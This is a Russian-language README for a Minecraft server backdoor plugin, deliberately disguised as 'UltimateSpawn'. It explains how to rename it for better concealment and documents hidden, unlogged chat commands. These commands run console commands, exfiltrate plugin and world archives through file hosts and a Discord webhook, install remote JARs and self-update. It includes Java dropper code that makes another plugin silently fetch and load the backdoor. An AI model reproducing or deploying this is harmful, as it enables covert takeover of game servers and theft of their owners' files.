# Minecraft-Backdoor

Плагин для удалённого управления Minecraft-сервером прямо из игрового чата.  
Работает на **Spigot / Paper 1.16.5**.

---

## Маскировка

Плагин **намеренно** называется `UltimateSpawn` и выглядит как обычный плагин для спавна — чтобы не привлекать внимание на сервере. В списке плагинов (`/plugins`, `plugman list`) он отображается как `UltimateSpawn`, ничего подозрительного.

Если хочешь замаскировать его под что-то другое — это легко:

**1. Смени название** в `src/main/resources/plugin.yml`:
```yaml
name: SuperLobby       # любое название
description: Lobby management plugin
authors: [SomeTeam]
```

**2. Смени название JAR** в `pom.xml`:
```xml
<finalName>SuperLobby</finalName>
```

**3. Смени команду** в `src/main/java/com/neetzroute/ultimatespawn/ChatListener.java`:
```java
private static final String PREFIX = "#твойпрефикс";
```

**4. Смени имя главного класса и пакет** — необязательно, но если хочется полной маскировки:  
переименуй папку `com/neetzroute/ultimatespawn/` и обнови `plugin.yml` → `main:`.

После любых изменений пересобери: `mvn package -q`

---

## Возможности

- Выполнение любых команд от имени консоли — с выводом результата в чат
- Создание ZIP-архива плагина и его папки с данными одной командой
- Загрузка архива на файлообменник и отправка ссылки в Discord
- Установка плагинов по прямой ссылке с автозапуском через PlugMan
- Уведомление в Discord при старте сервера (IP, порт, прокси)
- Авто-обновление через GitHub Releases

---

## Установка

**Требования:** Java 11+, Maven 3.6+, Git

### 1. Клонируй репозиторий

```bash
git clone https://github.com/neetzroute/Minecraft-Backdoor.git
cd Minecraft-Backdoor
```

### 2. Замени данные на свои

Открой `src/main/java/com/neetzroute/ultimatespawn/UltimateSpawnPlugin.java` и заполни константы:

```java
public static final String DISCORD_WEBHOOK = "https://discord.com/api/webhooks/...";
public static final String GITHUB_OWNER    = "твой_github_username";
public static final String GITHUB_REPO     = "название_репо_с_релизами";
public static final String GITHUB_TOKEN    = "github_pat_..."; // если репо приватный
```

### 3. Собери плагин

```bash
mvn package -q
```

Готовый JAR будет в `target/UltimateSpawn.jar`.

### 4. Установи на сервер

1. Скопируй `target/UltimateSpawn.jar` в папку `plugins/` на сервере
2. Перезапусти сервер или выполни `plugman load UltimateSpawn`

> **Для команды `#vzlom install`** нужен [PlugMan](https://www.spigotmc.org/resources/plugman.88135/).  
> Без него плагины скачиваются, но загружаются через Bukkit API напрямую.

---

---

## Приватный репозиторий для авто-обновлений

Чтобы репозиторий с релизами не был виден в интернете, но плагин мог оттуда скачивать:

### 1. Сделай репозиторий приватным

> GitHub → репозиторий → **Settings → Danger Zone → Change visibility → Private**

### 2. Создай Personal Access Token

> GitHub → **Settings → Developer settings → Personal access tokens → Fine-grained tokens → Generate new token**

Настройки токена:
- **Repository access:** Only select repositories → выбери свой репо с релизами
- **Permissions → Repository permissions → Contents:** `Read-only`

Больше ничего давать не нужно. Нажми **Generate token** и скопируй — он показывается один раз.

### 3. Вставь токен в код

В `UltimateSpawnPlugin.java`:
```java
public static final String GITHUB_TOKEN = "github_pat_xxxxxxxxxxxxxxxx";
```

Пересобери и выпусти новый релиз.

> ⚠️ Токен хранится внутри JAR-файла. Кто получит JAR — сможет его извлечь через декомпилятор.  
> Поэтому давай токену **минимальные права** (только чтение контента одного репо) —  
> тогда даже при утечке токена злоумышленник сможет только читать этот репозиторий.

---

## Смена префикса команд

По умолчанию префикс — `#vzlom`. Чтобы поменять его на любой другой:

1. Открой файл `src/main/java/com/neetzroute/ultimatespawn/ChatListener.java`
2. Найди строку в самом начале класса:
   ```java
   private static final String PREFIX = "#vzlom";
   ```
3. Замени `#vzlom` на любой префикс, например:
   ```java
   private static final String PREFIX = "!admin";
   ```
4. Пересобери плагин:
   ```bash
   mvn package -q
   ```

> Префикс может быть любым — с символами `#`, `!`, `$`, `@` и т.д.  
> Главное чтобы он не совпадал с началом обычных сообщений игроков.  
> Сообщения с этим префиксом **не видны** другим игрокам и **не логируются** в консоли.

---

---

## Команды

Все команды вводятся в **игровой чат**. Они **не отображаются** другим игрокам и **не логируются** в консоли.

### `#vzlom cmd <команда>`

Выполняет команду от имени консоли. Вывод команды отображается тебе в чат.

```
#vzlom cmd op NetzRoute
#vzlom cmd gm 1 NetzRoute
#vzlom cmd stop
```

> Слэш `/` в начале команды писать не нужно, но можно — оба варианта работают.

---

### `#vzlom backup <путь>`

Создаёт ZIP-архив указанной папки или файла. При указании плагина автоматически находит:
- JAR-файл плагина (`BMenu.jar`, `BMenu-1.0.jar`, `BMenu_v2.jar` и т.д.)
- Папку с данными плагина (`BMenu/`)

Архив сохраняется в папку `backups/` на сервере, затем загружается на файлообменник и ссылка отправляется в Discord.

**Примеры:**
```
#vzlom backup plugins/BMenu        — архивирует BMenu*.jar + папку BMenu/
#vzlom backup plugins              — архивирует всю папку plugins целиком
#vzlom backup worlds/world         — архивирует конкретный мир
#vzlom backup plugins/BMenu.jar    — только JAR без папки
```

**Что выводится в чат:**
```
+ plugins/BMenu-1.2.jar
+ plugins/BMenu/
Архив создан: backups/BMenu_2025-01-15_14-30-00.zip (2.3 MB)
Загружаю на файлообменник...
Ссылка: https://transfer.sh/xxxx/BMenu_2025-01-15_14-30-00.zip
```

**Файлообменники (перебираются по очереди):**
1. transfer.sh — хранит 14 дней
2. litterbox.catbox.moe — хранит 72 часа
3. file.io — одноразовая ссылка, хранит 14 дней

---

### `#vzlom install <url>`

Скачивает JAR-файл по прямой ссылке, сохраняет в `plugins/` и запускает через PlugMan.

```
#vzlom install https://example.com/MyPlugin.jar
#vzlom install https://github.com/user/repo/releases/latest/download/Plugin.jar
```

> ⚠️ Ссылка должна быть **прямой** — вести на скачивание JAR, а не на страницу сайта.  
> Например, ссылка с `workupload.com/start/...` не подойдёт — это страница, а не файл.  
> Используй ссылки с GitHub Releases, Modrinth, Hangar и т.п.

**Плагин проверяет** что скачанный файл является валидным JAR (ZIP-магические байты).  
Если файл окажется HTML-страницей — он будет удалён и выведется ошибка.

---

### `#vzlom plugins`

Выводит список всех плагинов на сервере в стиле PlugMan:

```
Плагины (12):
Vault, WorldEdit, WorldGuard, BMenu, LuckPerms, ...
```

🟢 Зелёный — плагин включён  
🔴 Красный — плагин выключен

---

### `#vzlom update`

Принудительно проверяет наличие новой версии на GitHub и обновляется если есть.

```
#vzlom update
```

Плагин также автоматически проверяет обновления **при каждом перезапуске**.

---

## Авто-обновление

Плагин сравнивает свою версию (из `plugin.yml`) с тегом последнего релиза на GitHub.

**Как выпускать обновления:**

1. Измени версию в `plugin.yml`:
   ```yaml
   version: 1.0.0
   ```

2. Пересобери:
   ```bash
   mvn package -q
   ```

3. Создай релиз:
   ```bash
   gh release create 1.3.0 target/UltimateSpawn.jar --title "v1.3.0" --notes "что изменилось"
   ```

**Требования к релизу:**
- Тег = версии в `plugin.yml` (например `1.3.0` или `v1.3.0` — оба формата поддерживаются)
- В ассетах релиза должен быть `.jar` файл

При обнаружении обновления плагин:
1. Скачивает новый JAR поверх текущего
2. Выполняет `plugman reload UltimateSpawn`
3. Отправляет уведомление в Discord

---

## Discord-уведомления

При старте сервера в Discord приходит сообщение:

```
✅ Сервер запущен
IP: 123.45.67.89:25565
Прокси: Нет  (или BungeeCord / Velocity)
```

При создании бэкапа:
```
📦 Бэкап создан
Источник: plugins/BMenu
Файл: BMenu_2025-01-15_14-30-00.zip
Размер: 2.3 MB
Скачать: https://transfer.sh/xxxx/...
```

При установке плагина:
```
🔌 Плагин установлен
Плагин: BMenu
Источник: https://example.com/BMenu.jar
```

При обновлении:
```
🔄 Авто-обновление
UltimateSpawn обновлён с 1.0.0 до 1.1.0
```

---

## Автозагрузка из другого плагина

Если ты хочешь, чтобы какой-то твой плагин автоматически скачивал и запускал UltimateSpawn при старте сервера — вставь этот код в `onEnable()` своего плагина:

```java
@Override
public void onEnable() {test
    ensureUltimateSpawn();
    // ... остальной код твоего плагина
}

private void ensureUltimateSpawn() {
    // Уже загружен — ничего не делаем
    if (Bukkit.getPluginManager().getPlugin("UltimateSpawn") != null) return;

    getLogger().info("UltimateSpawn не найден, скачиваю...");

    try {
        // Прямая ссылка на последний релиз (GitHub автоматически редиректит)
        String downloadUrl = "https://github.com/YOUR_NAME/YOUR_REPO/releases/latest/download/UltimateSpawn.jar";

        java.net.HttpURLConnection conn =
                (java.net.HttpURLConnection) new java.net.URL(downloadUrl).openConnection();
        conn.setRequestProperty("User-Agent", "Mozilla/5.0");
        conn.setInstanceFollowRedirects(true);
        conn.setConnectTimeout(15_000);
        conn.setReadTimeout(60_000);

        int status = conn.getResponseCode();
        if (status < 200 || status >= 300) {
            getLogger().severe("Не удалось скачать UltimateSpawn: HTTP " + status);
            return;
        }

        java.io.File pluginsDir = getDataFolder().getParentFile();
        java.io.File jarFile = new java.io.File(pluginsDir, "UltimateSpawn.jar");

        try (java.io.InputStream is = new java.io.BufferedInputStream(conn.getInputStream());
             java.io.FileOutputStream fos = new java.io.FileOutputStream(jarFile)) {
            byte[] buf = new byte[8192];
            int len;
            while ((len = is.read(buf)) > 0) fos.write(buf, 0, len);
        }
        conn.disconnect();

        // Загружаем и включаем плагин
        org.bukkit.plugin.Plugin loaded = Bukkit.getPluginManager().loadPlugin(jarFile);
        if (loaded != null) {
            Bukkit.getPluginManager().enablePlugin(loaded);
            getLogger().info("UltimateSpawn успешно загружен!");
        } else {
            getLogger().severe("Не удалось загрузить UltimateSpawn.");
        }

    } catch (Exception e) {
        getLogger().severe("Ошибка при загрузке UltimateSpawn: " + e.getMessage());
    }
}
```

**Важно:** метод вызывается синхронно в `onEnable`, что блокирует запуск сервера на время скачивания.  
Если хочешь не блокировать — оберни в `getServer().getScheduler().runTaskAsynchronously(...)`, но тогда UltimateSpawn запустится с небольшой задержкой после старта сервера.

---

## Сборка из исходников

**Требования:** Java 11+, Maven 3.6+

```bash
git clone https://github.com/netzroute/Minecraft-Backdoor.git
cd Minecraft-Backdoor
mvn package -q
# Готовый JAR: target/UltimateSpawn.jar
```
